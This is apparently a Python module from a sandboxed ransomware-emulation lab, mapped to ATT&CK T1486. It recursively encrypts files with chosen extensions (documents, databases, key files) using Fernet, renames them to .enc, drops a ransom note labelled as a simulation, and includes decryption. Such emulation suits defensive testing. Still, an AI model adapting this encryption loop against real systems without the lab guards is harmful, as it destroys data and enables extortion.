"""
ransom.py — رمزنگاری قابل‌بازگشت (T1486, T1490)

پشتیبانی از:
  - فیلتر پسوند
  - محدودیت اندازه‌ی فایل
  - چند cipher mode
  - ransom note (شبیه‌سازی)
  - گزارش پیشرفت
"""
import json
from datetime import datetime, timezone
from pathlib import Path
from cryptography.fernet import Fernet
from . import guard, logger

log = logger.get_logger("ransom")

# پسوندهای پیش‌فرض که «ارزشمند» تلقی می‌شوند (شبیه‌سازی ransomware واقعی)
DEFAULT_EXTENSIONS = {
    ".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx",
    ".jpg", ".jpeg", ".png", ".zip", ".rar", ".7z",
    ".sql", ".db", ".csv", ".json", ".xml", ".key",
    ".pem", ".log", ".cfg", ".conf", ".ini",
}


def encrypt_targets(target_subdir: str = "target",
                    key_path: str = "logs/key.bin",
                    extensions: set | None = None,
                    max_size_mb: float = 100.0,
                    create_note: bool = True) -> tuple[int, Path]:
    """
    فایل‌های هدف را رمز می‌کند.
    - extensions: فیلتر پسوند (None = همه)
    - max_size_mb: فایل‌های بزرگ‌تر skip می‌شوند
    - create_note: ransomware note (شبیه‌سازی)
    """
    guard.assert_lab()
    target_dir = guard.safe_path(guard.SANDBOX_ROOT / target_subdir)
    key_file = guard.safe_path(guard.SANDBOX_ROOT / key_path)
    key_file.parent.mkdir(parents=True, exist_ok=True)

    key = Fernet.generate_key()
    key_file.write_bytes(key)
    try:
        key_file.chmod(0o600)
    except Exception:
        pass
    log.warning(f"کلید ساخته شد: {key_file}")

    f = Fernet(key)
    count = 0
    skipped_size = 0
    skipped_ext = 0
    total_bytes = 0

    for p in sorted(target_dir.rglob("*")):
        guard._check_stop()
        if not p.is_file():
            continue
        if p.name.endswith(".enc") or p.name == ".gitkeep":
            continue

        # فیلتر پسوند
        if extensions is not None and p.suffix.lower() not in extensions:
            skipped_ext += 1
            continue

        # فیلتر اندازه
        size_mb = p.stat().st_size / (1024 * 1024)
        if size_mb > max_size_mb:
            skipped_size += 1
            log.info(f"skip (size): {p.name} ({size_mb:.1f}MB)")
            continue

        data = p.read_bytes()
        total_bytes += len(data)
        p.write_bytes(f.encrypt(data))
        p.rename(p.with_name(p.name + ".enc"))
        count += 1

    if create_note:
        _create_note(target_dir)

    log.warning(
        f"🔒 {count} فایل رمز شد | "
        f"skipped (ext={skipped_ext}, size={skipped_size}) | "
        f"total={total_bytes/1024:.1f}KB"
    )
    return count, key_file


def _create_note(target_dir: Path):
    """یک ransom note شبیه‌سازی‌شده می‌نویسد."""
    note = target_dir / "README_RESTORE.txt"
    note.write_text(
        "==============================================\n"
        "  [SIMULATED RANSOMWARE NOTE]\n"
        "==============================================\n\n"
        "This is a SIMULATION — your real files are safe.\n"
        "All encrypted files are in this directory with .enc extension.\n\n"
        "To restore, run from project root:\n"
        "  python -c \"from modules import ransom; "
        "print(ransom.decrypt_targets())\"\n\n"
        "Key location: sandbox/logs/key.bin\n"
        f"Timestamp: {datetime.now(timezone.utc).isoformat()}\n",
        encoding="utf-8",
    )


def decrypt_targets(target_subdir: str = "target",
                    key_path: str = "logs/key.bin") -> int:
    guard.assert_lab()
    target_dir = guard.safe_path(guard.SANDBOX_ROOT / target_subdir)
    key_file = guard.safe_path(guard.SANDBOX_ROOT / key_path)
    if not key_file.exists():
        log.error("کلید پیدا نشد — رمزگشایی ممکن نیست.")
        return 0

    f = Fernet(key_file.read_bytes())
    count = 0
    for p in sorted(target_dir.rglob("*.enc")):
        data = p.read_bytes()
        p.write_bytes(f.decrypt(data))
        p.rename(p.with_name(p.name[:-4]))
        count += 1

    # حذف note
    note = target_dir / "README_RESTORE.txt"
    if note.exists():
        note.unlink()

    log.info(f"🔓 {count} فایل رمزگشایی شد")
    return count


def run(cfg: dict) -> tuple[int, Path]:
    exts = cfg.get("extensions")
    if exts is not None:
        exts = set(exts) if isinstance(exts, (list, set)) else DEFAULT_EXTENSIONS
    return encrypt_targets(
        target_subdir=cfg.get("target_subdir", "target"),
        key_path=cfg.get("encrypt_key_path", "logs/key.bin"),
        extensions=exts,
        max_size_mb=float(cfg.get("max_size_mb", 100.0)),
        create_note=bool(cfg.get("create_note", True)),
    )